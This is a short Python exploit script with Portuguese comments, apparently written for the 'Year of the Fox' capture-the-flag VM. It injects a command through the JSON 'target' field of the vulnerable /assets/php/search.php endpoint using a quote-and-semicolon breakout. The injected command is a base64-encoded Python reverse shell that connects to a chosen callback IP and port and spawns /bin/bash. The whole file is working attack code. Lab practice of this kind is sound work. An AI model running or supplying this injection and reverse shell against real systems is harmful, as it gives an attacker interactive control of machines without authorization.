#!/usr/bin/env python3
"""Aciona uma shell reversa pela busca vulnerável de Year of the Fox."""

import argparse
import base64

import requests


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("url", help="URL base da VM")
    parser.add_argument("username")
    parser.add_argument("password")
    parser.add_argument("callback_ip", help="IP VPN da máquina atacante")
    parser.add_argument("callback_port", type=int)
    args = parser.parse_args()

    program = (
        "import os,socket,pty;"
        "s=socket.socket();"
        f"s.connect(({args.callback_ip!r},{args.callback_port}));"
        "[os.dup2(s.fileno(),fd) for fd in (0,1,2)];"
        "pty.spawn('/bin/bash')"
    )
    encoded = base64.b64encode(program.encode()).decode()
    command = f"python3 -c 'exec(__import__(\"base64\").b64decode(\"{encoded}\"))'"
    payload = f'";{command} "'
    try:
        response = requests.post(
            args.url.rstrip("/") + "/assets/php/search.php",
            auth=(args.username, args.password),
            json={"target": payload},
            timeout=10,
        )
        print(f"HTTP {response.status_code}: {response.text}")
    except requests.Timeout:
        print("A requisição ficou pendente; confira a conexão no listener.")


if __name__ == "__main__":
    main()
